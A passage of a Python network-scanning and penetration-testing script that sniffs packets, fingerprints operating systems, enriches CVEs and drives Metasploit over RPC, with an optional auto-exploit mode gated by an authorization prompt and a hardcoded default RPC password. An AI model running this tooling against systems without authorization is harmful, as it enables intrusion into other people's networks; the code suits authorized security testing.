        GP.log(f"\n  🐕 [Smart Watchdog] Zero-result analysis")
        GP.log(f"  {'─' * 62}")
        reasons = []
        if not diag.get("nmap_binary"):
            reasons.append("Nmap binary not installed or not in PATH")
        if not diag.get("python_nmap"):
            reasons.append("python-nmap module cannot execute nmap")
        if not diag.get("ping"):
            reasons.append("Target does not answer ICMP echo")
        if not diag.get("arp"):
            reasons.append("Target is not in ARP cache (not on local L2 segment)")
        if not diag.get("tcp_probe"):
            reasons.append("None of the common ports responded to raw TCP")
        if not reasons:
            reasons.append("Diagnostics look OK — target likely blocks probes")
        for r in reasons:
            GP.log(f"     · {r}")
        GP.log(f"  {'─' * 62}")
        GP.log(f"     Recommendations:")
        GP.log(f"     · Try a smaller port range (e.g. 20-200)")
        GP.log(f"     · Confirm target is alive: ping {self.target_ip}")
        GP.log(f"  {'─' * 62}")

    def _print_range_summary(self):
        GP.log(f"\n  {'─' * 70}")
        GP.log(f"  📋 RANGE ENUMERATION {self.port_start}–{self.port_end}")
        GP.log(f"  {'─' * 70}")
        open_set = set(self.open_ports)
        ranges = []
        cur_start = cur_end = None
        cur_status = None
        for port in range(self.port_start, self.port_end + 1):
            status = "OPEN" if port in open_set else "CLOSED/FILTERED"
            if cur_status == status and cur_end is not None and port == cur_end + 1:
                cur_end = port
            else:
                if cur_status is not None:
                    ranges.append((cur_start, cur_end, cur_status))
                cur_start = cur_end = port
                cur_status = status
        if cur_status is not None:
            ranges.append((cur_start, cur_end, cur_status))
        for start, end, status in ranges:
            sym = "✅ OPEN" if status == "OPEN" else "⛔ CLOSED/FILTERED"
            port_str = f"{start}" if start == end else f"{start}-{end}"
            count = end - start + 1
            unit = "port" if count == 1 else "ports"
            GP.log(f"  {port_str:<18} → {sym:<22} ({count} {unit})")
        total = self.port_end - self.port_start + 1
        GP.log(f"  {'─' * 70}")
        GP.log(f"  Total     : {total}")
        GP.log(f"  ✅ Open   : {len(open_set)}"
               + (f"  →  {sorted(open_set)}" if open_set else ""))
        GP.log(f"  ⛔ Closed : {total - len(open_set)}")
        GP.log(f"  {'─' * 70}")

    def _packet_callback(self, pkt):
        if IP not in pkt:
            return
        if TCP in pkt:
            self.captured_packets.append({
                "src": pkt[IP].src, "dst": pkt[IP].dst,
                "sport": pkt[TCP].sport, "dport": pkt[TCP].dport,
                "flags": str(pkt[TCP].flags), "proto": "TCP",
            })
        elif UDP in pkt:
            self.captured_packets.append({
                "src": pkt[IP].src, "dst": pkt[IP].dst,
                "sport": pkt[UDP].sport, "dport": pkt[UDP].dport,
                "proto": "UDP",
            })

    def _sniff_worker(self, interface):
        try:
            sniff(iface=interface, prn=self._packet_callback,
                  stop_filter=lambda p: not self.sniffing_active, store=False)
        except PermissionError:
            GP.log("  ❌ [Scapy] Permission denied (CAP_NET_RAW required).")
        except Exception as e:
            GP.log(f"  ❌ [Scapy] Error: {e}")
        finally:
            self.sniffing_active = False

    def start_sniffing(self, interface=None, duration=5):
        _header(f"📡 PACKET CAPTURE ({duration}s)")
        if not self._has_raw_socket_permission():
            GP.log("  ⚠️  No root privileges → capture SKIPPED.")
            GP.enter_phase("Packet Capture", 10.0)
            GP.set_phase_progress(100.0, "skipped (no root)")
            return
        GP.enter_phase("Packet Capture", 10.0)
        GP.log("  📡 Live Feed Iniciado. Escuchando tráfico de red…")
        self.sniffing_active = True
        self.sniff_thread = threading.Thread(
            target=self._sniff_worker, args=(interface,), daemon=True)
        self.sniff_thread.start()
        for i in range(duration):
            time.sleep(1)
            GP.set_phase_progress((i + 1) * 100 / duration,
                                  f"{i+1}s · {len(self.captured_packets)} pkts")
        self.sniffing_active = False
        if self.sniff_thread:
            self.sniff_thread.join(timeout=2)
        GP.log(f"\n  ✅ Capture finished. Total packets saved: {len(self.captured_packets)}")

    def detect_os(self):
        result = {"family": "unknown", "distribution": "",
                  "confidence": 0, "evidence": []}
        for match in self._nmap_os_matches:
            name = (match.get("name") or "").lower()
            try:
                acc = int(match.get("accuracy", 0))
            except (ValueError, TypeError):
                acc = 0
            if acc < 70 or not name:
                continue
            if "windows" in name:
                result["family"] = "windows"
                result["confidence"] = max(result["confidence"], acc)
                result["evidence"].append(f"Nmap OS: {match['name']} ({acc}%)")
                break
            if any(k in name for k in ("mac os", "macos", "darwin", "osx")):
                result["family"] = "macos"
                result["confidence"] = max(result["confidence"], acc)
                result["evidence"].append(f"Nmap OS: {match['name']} ({acc}%)")
                break
            if any(k in name for k in ("freebsd", "openbsd", "netbsd")):
                result["family"] = "bsd"
                result["distribution"] = name.split()[0]
                result["confidence"] = max(result["confidence"], acc)
                result["evidence"].append(f"Nmap OS: {match['name']} ({acc}%)")
                break
            if any(k in name for k in ("linux", "ubuntu", "debian", "centos",
                                        "fedora", "red hat", "rhel", "alpine",
                                        "arch", "gentoo", "suse")):
                result["family"] = "linux"
                for distro in ("ubuntu", "debian", "centos", "fedora",
                               "red hat", "rhel", "alpine", "arch",
                               "gentoo", "suse", "opensuse"):
                    if distro in name:
                        result["distribution"] = distro
                        break
                result["confidence"] = max(result["confidence"], acc)
                result["evidence"].append(f"Nmap OS: {match['name']} ({acc}%)")
                break
        texts = []
        for r in self.scan_results:
            for key in ("product", "version", "service", "details", "vulnerability"):
                val = r.get(key)
                if val:
                    texts.append(str(val)[:800])
        combined = " ".join(texts).lower()
        if result["family"] == "unknown":
            for kw in ("microsoft-iis", "microsoft windows", "win64", "win32",
                       "windows server"):
                if kw in combined:
                    result["family"] = "windows"
                    result["evidence"].append(f'Banner: "{kw}"')
                    result["confidence"] += 40
                    break
        if result["family"] == "unknown":
            for kw in ("ubuntu", "debian", "centos", "fedora", "red hat",
                       "rhel", "alpine", "arch linux", "gentoo",
                       "opensuse", "suse linux", "linux", "unix"):
                if kw in combined:
                    result["family"] = "linux"
                    if kw not in ("linux", "unix"):
                        result["distribution"] = kw
                    result["evidence"].append(f'Banner: "{kw}"')
                    result["confidence"] += 30
                    break
        ports = set(self.open_ports)
        if result["family"] == "unknown":
            if 445 in ports or 139 in ports or 3389 in ports:
                result["family"] = "windows"; result["confidence"] += 20
            elif 548 in ports:
                result["family"] = "macos"; result["confidence"] += 20
            elif 22 in ports:
                result["family"] = "linux"; result["confidence"] += 10
        if result["confidence"] > 100:
            result["confidence"] = 100
        return result

    def enrich_cves(self):
        cves = set()
        for r in self.scan_results:
            if r.get("status") in ("VULNERABLE", "POTENTIAL_VULN"):
                text = f"{r.get('vulnerability', '')} {r.get('details', '')}"
                cves.update(_extract_cves(text))
        if not cves:
            GP.log("  → No CVEs to enrich.")
            GP.enter_phase("CVE Enrichment", 10.0)
            GP.set_phase_progress(100.0, "no CVEs")
            return
        GP.log(f"  🌐 Querying {len(cves)} CVE(s) on NVD, CIRCL, MITRE and EPSS…")
        GP.enter_phase("CVE Enrichment", 10.0)
        enriched = self.enricher.enrich(cves)
        CVEEnricher.print_enrichment(enriched)
        for cve, sources in enriched.items():
            for src, data in sources.items():
                if data and "error" not in data:
                    self.scan_results.append({
                        "status": "CVE_ENRICHED",
                        "cve": cve,
                        "source": f"enricher_{src}",
                        "description": data.get("description"),
                        "cvss": data.get("cvss"),
                        "epss": data.get("epss"),
                        "published": data.get("published") or data.get("date"),
                    })
        GP.set_phase_progress(100.0, "enrichment done")

    def export_results(self):
        _header("📊 EXPORTING RESULTS")
        if not self.scan_results and not self.captured_packets:
            GP.log("  → No data.")
            GP.enter_phase("Export", 1.0)
            GP.set_phase_progress(100.0, "no data")
            return
        GP.enter_phase("Export", 1.0)

        def _try_save(df, base_name):
            candidates = [
                f"{base_name}.csv",
                f"{base_name}_{int(time.time())}.csv",
                os.path.join(os.path.expanduser("~"), f"{base_name}.csv"),
                os.path.join("/tmp", f"{base_name}.csv"),
            ]
            for path in candidates:
                try:
                    df.to_csv(path, index=False)
                    return path
                except (PermissionError, OSError):
                    continue
            return None

        if self.scan_results:
            df = pd.DataFrame(self.scan_results)
            f = _try_save(df, f"scan_results_{self.target_ip}")
            GP.log(f"  ✅ Scan saved: {f}  ({len(df)} rows)" if f
                   else "  ❌ Could not save scan results")
            GP.set_phase_progress(50.0, "scan saved")
        if self.captured_packets:
            df = pd.DataFrame(self.captured_packets)
            f = _try_save(df, f"captured_packets_{self.target_ip}")
            GP.log(f"  ✅ Packets saved: {f}  ({len(df)} rows)" if f
                   else "  ❌ Could not save captured packets")
            GP.set_phase_progress(100.0, "packets saved")
        else:
            GP.set_phase_progress(100.0, "done")

    def print_summary(self):
        _header(f"📋 FINAL SUMMARY — {self.target_ip}")
        os_fam = self.os_info.get("family", "unknown").upper()
        os_dist = f" / {self.os_info['distribution']}" if self.os_info.get("distribution") else ""
        GP.log(f"\n🖥️  OS: {os_fam}{os_dist}  (confidence {self.os_info.get('confidence', 0)}%)")
        for ev in self.os_info.get("evidence", [])[:3]:
            GP.log(f"     · {ev}")

        if self.device_info:
            GP.log(f"\n📱 Device:")
            DeviceDetector.print_device_info(self.device_info)

        GP.log(f"\n🔓 Open ports: {len(self.open_ports)}")
        GP.log("   " + (", ".join(map(str, sorted(self.open_ports))) or "None"))
        servicios = {
            r["port"]: f"{r.get('service','?')} {r.get('product','')} {r.get('version','')}".strip()
            for r in self.scan_results if r.get("status") == "OPEN (Nmap)"
        }
        GP.log(f"\n🛠️  Services: {len(servicios)}")
        for p in sorted(servicios):
            GP.log(f"   • {p:<6} → {servicios[p]}")

        vulns = [r for r in self.scan_results if r.get("status") == "VULNERABLE"]
        GP.log(f"\n⚠️  Vulnerabilities: {len(vulns)}")
        for v in vulns:
            sev = v.get("severity", "")
            conf = v.get("confidence", "")
            extra = f" [{sev}]" if sev else ""
            extra += f" (conf {conf}%)" if conf != "" else ""
            GP.log(f"   • Port {v['port']:<6} → {v['vulnerability']}{extra}")

        enriched = [r for r in self.scan_results if r.get("status") == "CVE_ENRICHED"]
        if enriched:
            GP.log(f"\n🌐 Enriched CVEs:")
            seen = set()
            for e in enriched:
                cve = e["cve"]
                if cve in seen:
                    continue
                seen.add(cve)
                extras = []
                if e.get("cvss") is not None:
                    extras.append(f"CVSS {e['cvss']}")
                if e.get("epss") is not None:
                    try:
                        extras.append(f"EPSS {float(e['epss']):.4f}")
                    except (ValueError, TypeError):
                        pass
                extras_str = " | " + " | ".join(extras) if extras else ""
                GP.log(f"   • {cve}{extras_str}")

        for key, (label, field) in {
            "MSF_AUX": ("🔧 Auxiliaries", "msf_module"),
            "MSF_EXPLOIT": ("💥 Exploits", "msf_module"),
            "MSF_DRYRUN": ("🔍 Dry-run", "msf_module"),
            "MSF_EXPLOIT_NO_RESULT": ("❓ Exploits without result", "msf_module"),
        }.items():
            items = [r for r in self.scan_results if r.get("status") == key]
            if items:
                GP.log(f"\n{label}: {len(items)}")
                for it in items:
                    GP.log(f"   • {it[field]} (port {it['port']})")

        sessions = [r for r in self.scan_results
                    if r.get("status") == "MSF_EXPLOIT" and r.get("session")]
        if sessions:
            GP.log(f"\n🎉 OPEN SESSIONS: {len(sessions)}")

        GP.log(f"\n📦 Packets captured: {len(self.captured_packets)}")
        if self.manager.msf_rpc_port:
            GP.log(f"🎯 Metasploit RPC: {self.manager.msf_rpc_port}")
        GP.log("\n" + "=" * 72 + "\n")

    def run(self, msf_password="msf123", sniff_duration=5,
            verbose_ports=None, auto_exploit=False, aggressive=False):
        _header(f"🚀 STARTING SCANNER ON {self.target_ip}")
        self.scan_ports(verbose=verbose_ports)
        self.start_sniffing(duration=sniff_duration)
        _header("🌐 CVE ENRICHMENT (public APIs)")
        self.enrich_cves()
        _header("🧰 CONFIGURING METASPLOIT")
        GP.enter_phase("Metasploit Config", 5.0)
        port = self.manager.obtain_msf_rpc_port(msf_password)
        if port:
            GP.log(f"  🎯 RPC port: {port}")
            GP.enter_phase("MSF Execution", 14.0)
            self.manager.smart_run(auto_exploit=auto_exploit, aggressive=aggressive)
        else:
            GP.log("  ❌ Could not establish RPC.")
            GP.enter_phase("MSF Execution", 14.0)
            GP.set_phase_progress(100.0, "no RPC")
        self.export_results()
        self.print_summary()
        GP.finish()
        self.manager.cleanup_jobs()


# ======================================================================
# INTERACTIVE INTERFACE
# ======================================================================

def _ask(prompt, default):
    raw = input(prompt).strip()
    return raw if raw else default


def _ask_port_range():
    while True:
        raw = _ask(
            "Port range ('80', '20-100', or 'full' for 1-65535) [20-100]: ",
            "20-100").strip().rstrip(".")
        if raw.lower() in ("full", "all", "0-65535", "1-65535"):
            return 1, 65535
        try:
            if "-" in raw:
                a, b = raw.split("-", 1)
                s, e = int(a.strip()), int(b.strip())
            else:
                s = e = int(raw)
            if not (1 <= s <= e <= 65535):
                raise ValueError
            return s, e
        except ValueError:
            print("  ⚠️  Invalid. Use '80', '20-100', or 'full' (1-65535).")


def _ask_int(prompt, default, minimum=1):
    while True:
        try:
            v = int(_ask(prompt, str(default)))
            if v >= minimum:
                return v
        except ValueError:
            pass
        print(f"  ⚠️  Enter an integer ≥ {minimum}.")


def _ask_yes_no(prompt, default="n"):
    raw = _ask(prompt, default).lower()
    return raw in ("y", "yes", "1")


def _validate_ip(ip):
    """Valida formato de IP y detecta typos comunes (198 vs 192)."""
    try:
        parts = ip.split(".")
        if len(parts) != 4:
            return False, "formato inválido"
        octets = [int(p) for p in parts]
        if any(o < 0 or o > 255 for o in octets):
            return False, "octeto fuera de rango"
        if octets[0] == 198 and octets[1] == 168:
            return False, ("posible typo: 198.168.x.x es IP pública. "
                           "¿Quisiste decir 192.168.x.x?")
        return True, ""
    except ValueError:
        return False, "no es una IP válida"


if __name__ == "__main__":
    print_banner()

    TARGET_IP = ""
    while True:
        raw = input("  Target IP: ").strip()
        if not raw:
            print("  ⚠️  Target IP is required.")
            continue
        valid, err = _validate_ip(raw)
        if not valid:
            print(f"  ⚠️  {err}")
            resp = input("     Continue anyway? [y/N]: ").strip().lower()
            if resp != "y":
                continue
        TARGET_IP = raw
        break

    PORT_RANGE     = _ask_port_range()
    THREADS_COUNT  = _ask_int("  Threads (socket fallback only) [200]: ", 200)
    MSF_PASSWORD   = _ask("  MSF RPC password [msf123]: ", "msf123")
    SNIFF_DURATION = _ask_int("  Sniff duration (s) [5]: ", 5)

    print("\n  ── EXPLOITATION MODE ──")
    AUTO_EXPLOIT = _ask_yes_no("  Auto-exploit when check confirms VULNERABLE? [y/N]: ", "n")
    AGGRESSIVE = False
    if AUTO_EXPLOIT:
        AGGRESSIVE = _ask_yes_no("  Aggressive mode (no per-module prompts)? [y/N]: ", "n")

    print("\n" + "-" * 72)
    print(f"  ➤ Target       : {TARGET_IP}")
    print(f"  ➤ Ports        : {PORT_RANGE[0]}–{PORT_RANGE[1]}  "
          f"({PORT_RANGE[1] - PORT_RANGE[0] + 1} total)")
    print(f"  ➤ Threads      : {THREADS_COUNT} (socket fallback only)")
    print(f"  ➤ Password     : {'*' * len(MSF_PASSWORD)}")
    print(f"  ➤ Sniff        : {SNIFF_DURATION}s")
    print(f"  ➤ Auto-exploit : {'✅ YES' if AUTO_EXPLOIT else '❌ NO (dry-run)'}")
    if AUTO_EXPLOIT:
        print(f"  ➤ Aggressive   : {'✅ YES (no prompts)' if AGGRESSIVE else '❌ NO (will prompt)'}")
    print("-" * 72)

    if AUTO_EXPLOIT:
        print("\n  ⚠️  Auto-exploit will launch REAL exploits.")
        print("     Only against systems with EXPLICIT written authorization.")
        if not _ask_yes_no("  Do you confirm you have authorization? [y/N]: ", "n"):
            print("  ⛔ Aborting.")
            sys.exit(1)

    scanner = AdvancedNetworkScanner(TARGET_IP, PORT_RANGE, THREADS_COUNT)
    try:
        scanner.run(
            msf_password=MSF_PASSWORD,
            sniff_duration=SNIFF_DURATION,
            verbose_ports=None,
            auto_exploit=AUTO_EXPLOIT,
            aggressive=AGGRESSIVE,
        )
    except KeyboardInterrupt:
        print("\n⛔ Interrupted.")
        GP.finish()
        scanner.manager.cleanup_jobs()
    except Exception as e:
        print(f"\n❌ Error: {e}")
        import traceback
        traceback.print_exc()
        GP.finish()
        scanner.manager.cleanup_jobs()
